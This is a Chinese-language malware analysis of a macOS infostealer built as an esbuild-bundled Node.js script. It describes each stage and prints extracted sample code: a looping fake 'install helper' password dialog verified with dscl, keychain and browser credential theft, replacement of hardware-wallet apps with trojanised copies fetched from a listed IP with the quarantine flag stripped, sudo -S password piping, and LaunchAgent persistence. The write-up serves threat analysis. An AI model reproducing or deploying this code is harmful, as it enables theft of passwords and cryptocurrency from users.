# [sample] MacStealer_EsbuildNode9Hit_d72c1c75（1.30 MB esbuild Node.js 全能 macOS 窃密器：假辅助工具密码框、钥匙串、钱包应用替换与 LaunchAgent 持久化）

* **攻击类型**：密码框诱导 · `esbuild` 打包 Node.js 跨平台脚本驱动 `osascript` 假密码弹窗、`dscl` 本地验密、钥匙串/浏览器窃密、硬件钱包应用替换与持久化
* **活跃时间与地区**：2025–2026 年在野捕获（内嵌拉取 `Node.js v23.5.0`；MalwareBazaar 收录样本，原档案未披露具体发案数、感染量或涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacStealer-EsbuildJS`（归属 AMOS / MacStealer 生态）
  * **C2 与远程端点**：`http://208.76.223.59/p2p`（压缩包 `/tmp/out.zip` 数据回传，最多重试 40 次）、`http://217.69.11.99/`（木马化钱包客户端下载源）、`https://nodejs.org/download/release/v23.5.0/node-v23.5.0-darwin-x64.tar.xz`（独立 Node.js 运行时自举下载）、`https://api.github.com/user`（GitHub Token 有效性探测）
  * **目标应用与持久化项**：检测并替换 `/Applications/Ledger Live.app`、`/Applications/Ledger Wallet.app`、`/Applications/Trezor Suite.app`；写入 `~/Library/LaunchAgents/com.user.nodestart.plist`；伪装应用提示 `"Application wants to install helper"`
  * **载荷属性**：`1,300,044` 字节单文件 `esbuild` CommonJS `.js` 脚本（无签名、无 Mach-O/DMG 外壳）
  * **核心载荷 SHA-256**：`d72c1c75958ad7c68ef2fb2480fa9ebe185e457f3b62047b31565857fa06a51a`
  * **外层归档 SHA-256**：`4cde4c847f0187a67f8227b44434c71c004bcd90dc1246c198f8be01d7e0d831`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-EsbuildJS_d72c1c75958a_d72c1c75958ad7c68ef2fb2480fa9ebe185e457f3b62047b31565857fa06a51a.zip`；解包载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-EsbuildJS_d72c1c75958ad7c6.js`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：esbuild 单文件 Node.js 载荷投递与启动

* **行为序列与强迫交互**：
  1. 攻击者使用 `esbuild`（生成 `__commonJS` / `__getOwnPropNames` 脚手架）将 `pend` 等 npm 依赖、Node.js `FileGrabber` 采集类与大段内嵌 `appleScriptCode` 打包为单个 `1.30 MB`（`1,300,044` 字节）JS 脚本，面向开发者或配置了 Node 环境的 macOS 主机分发。
  2. 脚本启动后，先通过 `appleScriptCode` 检查临时锁文件 `script_lock.tmp` 防止重复执行，并由 Node.js 主进程调用 `child_process.spawn("osascript", ["-"])` 将内嵌 AppleScript 代码经标准输入注入执行，同时并行启动 `FileGrabber` 异步收割本地凭据。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露外层投递网页或安装包引导文案（单文件 `.js` 从启动执行开始）。

#### 阶段 2：免密检查与循环弹出伪造“辅助工具安装”模态密码框

* **行为序列与强迫交互**：
  1. Embedded AppleScript 函数 `getpwd` 首先调用 `checkvalid(username, "")` 测试当前账户是否为空密码；若为空密码则直接尝试用 `security find-generic-password -ga "Chrome"` 提取密钥，否则立即进入无限 `repeat` 循环弹窗。
  2. 每次循环通过 `display dialog ... with icon caution buttons {"Continue"} default button "Continue" giving up after 150 with title "Application wants to install helper" with hidden answer` 拉起带警告图标、单 `"Continue"` 按钮与掩码输入框的系统模态对话框，诱导受害者交出登录密码。
  3. 用户提交输入后，脚本立即执行 `dscl . authonly <username> <password_entered>` 校验真伪；一旦输入错误或未通过验证，循环立即重新弹出同一对话框迫使重输，直到校验通过后调用 `savePasswordToKeychain(password_entered)`（存入 `pass_users_for_script`）并写入 `writemind & "pwd"`。
* **真实诱骗原话 / 界面文案**：

> **【样本内嵌 AppleScript 原生假密码弹窗文案（实测字节逐字提取）】**
> * 弹窗标题：`"Application wants to install helper"`（“应用程序想要安装辅助工具”）
> * 弹窗正文：`"Required Application Helper. Please enter password for continue."`（“需要应用程序辅助工具。请输入密码以继续。”）
> * 按钮与交互：仅设单一默认按钮 `"Continue"`（“继续”），带黄色警告图标（`with icon caution`）、密码掩码输入（`with hidden answer`）及 150 秒自动超时（`giving up after 150`），输入经 `dscl . authonly` 验证失败即无限循环重弹。

![阶段 2 实景 1（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：因虚拟机未预装 Node.js，抽取该样本内嵌 `appleScriptCode` 通过 `osascript` 运行，弹出标题为 `Application wants to install helper`、附带黄色警告图标且仅保留单按钮 `Continue`（无取消键）的假密码框](../../../../assets/samples/macos/d72c1c75958a_sequoia_ai_step1.png)

![阶段 2 实景 2（本机 macOS 15.8.3 Sequoia 真机 AI 交互实拍）：输入错误口令 `wrong123` 回车后，`dscl . authonly` 校验失败立即原位重弹完全相同的单按钮假密码框（随后实测按 `Esc` 键亦无法退出，形成强迫死循环）](../../../../assets/samples/macos/d72c1c75958a_sequoia_ai_step2.png)

#### 阶段 3：钥匙串、多浏览器与开发者凭据全量收割

* **行为序列与强迫交互**：
  1. Node.js 侧 `FileGrabber` 类并行执行多项采集任务：`copyKeychain()` 复制 `~/Library/Keychains/login.keychain-db`；`copySafariCookies()` 提取 `Cookies.binarycookies`；`copyNotes()` 窃取备忘录数据；`copyChromiumBrowsers()` 与 `copyFirefoxBrowsers()` 收集 Chrome/Brave 配置目录及 Firefox 的 `cookies.sqlite`、`formhistory.sqlite`、`key4.db`、`logins.json` 等核心库文件。
  2. 脚本还对配置文件、按扩展名筛选的本地文档以及环境中的 GitHub Token（调用 `https://api.github.com/user` 验证权限）进行全面搜刮。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（数据采集均在后台静默完成）。

#### 阶段 4：加密打包外传与硬件钱包客户端替换劫持

* **行为序列与强迫交互**：
  1. AppleScript 侧使用 `ditto -c -k --sequesterRsrc` 将采集目录打包为 `/tmp/out.zip`，随后调用 `send_data()` 附带 `uuid_machine` 头上传至 `http://208.76.223.59/p2p`（失败时每 3 秒重试一次，最多重试 40 次）。
  2. 随后脚本扫描 `/Applications/Ledger Live.app`、`/Applications/Ledger Wallet.app` 与 `/Applications/Trezor Suite.app` 是否存在；一旦发现受害者装有上述加密货币硬件钱包管理软件，即从 `http://217.69.11.99/` 下载木马化版本直接替换原应用，并使用 `xattr -c` 与 `xattr -dr com.apple.quarantine` 清除隔离属性以绕过 Gatekeeper 拦截。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 5：关闭通知干扰、自举 Node 运行时持久化与特权清痕

* **行为序列与强迫交互**：
  1. 脚本执行 `defaults write com.apple.notificationcenterui doNotDisturb -boolean true && killall NotificationCenter` 及 `showBanners -bool false` 关闭系统通知中心弹窗与横幅，屏蔽潜在安全或异常提示。
  2. 若系统缺少内置运行环境，脚本从官方源 `https://nodejs.org/download/release/v23.5.0/node-v23.5.0-darwin-x64.tar.xz` 下载独立 Node.js 解压至隐藏目录 `~/.config/system/.data/.nodejs/`，并写入 `~/Library/LaunchAgents/com.user.nodestart.plist` 通过 `launchctl load` 实现持久驻留。
  3. 最后删除 `/tmp/photos`、`/tmp/out.zip` 与采集临时目录，若具备 Root 条件且已取得密码，则调用 `echo <password> | sudo -S rm -rf ...` 彻底销毁临时工作区；同家族末尾亦常配合伪造的“应用已损坏建议推出映像”弹窗掩护退场。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露退场提示文案。

![阶段 5 实景（同家族行为序列参照 · 退场掩护用假“应用已损坏”警告弹窗）：同序列在后台窃密与持久化结束后弹出深色警告弹窗，提示应用已损坏且无法打开、建议推出磁盘映像，借此掩盖后台静默动作](../../../../assets/samples/macos/ref_lab_objsee_fake_damaged_alert.png)

---

### 真实样本静态逆向与代码对抗特征

* **核心 `osascript` 假密码框与 `dscl` 验密逻辑（样本明文提取）**：

```applescript
if checkvalid(username, "") then
	set result to do shell script "security 2>&1 > /dev/null find-generic-password -ga \"Chrome\" | awk \"{print $2}\""
	writeText(result as string, writemind & "masterpass-chrome")
	return ""
else
	repeat
		set result to display dialog "Required Application Helper. Please enter password for continue." default answer "" with icon caution buttons {"Continue"} default button "Continue" giving up after 150 with title "Application wants to install helper" with hidden answer
		set password_entered to text returned of result
		if checkvalid(username, password_entered) then
			savePasswordToKeychain(password_entered)
			writeText(password_entered, writemind & "pwd")
			return password_entered
		end if
	end repeat
end if
```

* **`dscl . authonly` 口令校验与硬件钱包应用替换/去隔离逻辑（样本明文提取）**：

```applescript
on checkvalid(username, password_entered)
	try
		set result to do shell script "dscl . authonly " & quoted form of username & space & quoted form of password_entered
		if result is not equal to "" then
			return false
		else
			return true
		end if
	on error
		return false
	end try
end checkvalid

set baseURL to "http://217.69.11.99/"
set hasLedgerLive to (do shell script "test -d " & quoted form of "/Applications/Ledger Live.app" & " && echo yes || echo no") is "yes"
set hasLedgerWallet to (do shell script "test -d " & quoted form of "/Applications/Ledger Wallet.app" & " && echo yes || echo no") is "yes"
set hasTrezor to (do shell script "test -d " & quoted form of "/Applications/Trezor Suite.app" & " && echo yes || echo no") is "yes"
...
do shell script "xattr -c " & quoted form of extractedApp & " 2>/dev/null || true"
do shell script "xattr -dr com.apple.quarantine " & quoted form of extractedApp & " 2>/dev/null || true"
```

* **Node.js `FileGrabber` 采集、`sudo -S` 清理与 `LaunchAgents` 持久化特征（样本明文提取）**：

```javascript
copyKeychain() {
  const keychainSource = path.join(this.homeDir, "Library/Keychains/login.keychain-db");
  const keychainDest = path.join(CONFIG.baseFolder, "keychain");
  this.copyFileToPath(keychainSource, keychainDest);
}
// 启动 osascript 管道并清理临时目录
var child = child_process.spawn("osascript", ["-"]);
...
child_process.execSync(`echo ${JSON.stringify(password)} | sudo -S rm -rf ${_tempF}`, {
  encoding: "utf8",
  stdio: ["pipe", "pipe", "pipe"]
});
```

```bash
if [ ! -f ~/.config/system/.data/.nodejs/node-v23.5.0-darwin-x64/bin/node ]; then
    mkdir -p ~/.config/system/.data/.nodejs
    curl -fsSL https://nodejs.org/download/release/v23.5.0/node-v23.5.0-darwin-x64.tar.xz | tar -xJ -C ~/.config/system/.data/.nodejs/
fi
# 写入 ~/Library/LaunchAgents/com.user.nodestart.plist 并执行 launchctl load
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇基于 MalwareBazaar 在野捕获实样及关联事件 `Atomic macOS Stealer AMOS 2025演进新增持久化后门与ClickFix分发` 逆向整理）。
* **真实下载样本**：
  * 核心载荷 SHA-256：`d72c1c75958ad7c68ef2fb2480fa9ebe185e457f3b62047b31565857fa06a51a`（外层归档 SHA-256：`4cde4c847f0187a67f8227b44434c71c004bcd90dc1246c198f8be01d7e0d831`）
  * 本地归档与载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-EsbuildJS_d72c1c75958a_d72c1c75958ad7c68ef2fb2480fa9ebe185e457f3b62047b31565857fa06a51a.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-EsbuildJS_d72c1c75958ad7c6.js`
